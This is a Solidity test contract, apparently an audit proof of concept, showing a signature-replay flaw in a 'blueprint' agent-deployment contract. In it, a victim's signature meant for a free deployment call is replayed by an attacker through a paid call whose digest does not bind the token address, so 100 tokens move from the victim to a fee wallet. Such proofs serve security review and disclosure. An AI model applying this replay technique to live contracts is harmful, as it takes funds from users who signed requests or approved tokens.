// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9003_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("victim_loss_amount", 100e18);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _protocol(feeWallet);

        // Admin setup: enable mockToken as payment token with a create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim normal setup: holds tokens and approves protocol for fees
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim signs a deployment-request digest (intending the free
        // createProjectIDAndDeploymentRequestWithSig path)
        bytes32 pid = keccak256("l01-victim-project");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pk, pid, proposal, url);

        uint256 balBefore = mockToken.balanceOf(victim);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // Attacker replays the victim's signature through the PAID
        // createAgentWithTokenWithSig path (same digest, tokenAddress not bound)
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        uint256 balAfter = mockToken.balanceOf(victim);
        uint256 feeAfter = mockToken.balanceOf(feeWallet);

        assertEq(balBefore - balAfter, 100e18, "victim did not pay via signature replay");
        assertEq(feeAfter - feeBefore, 100e18, "fee wallet did not receive replayed fee");
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}

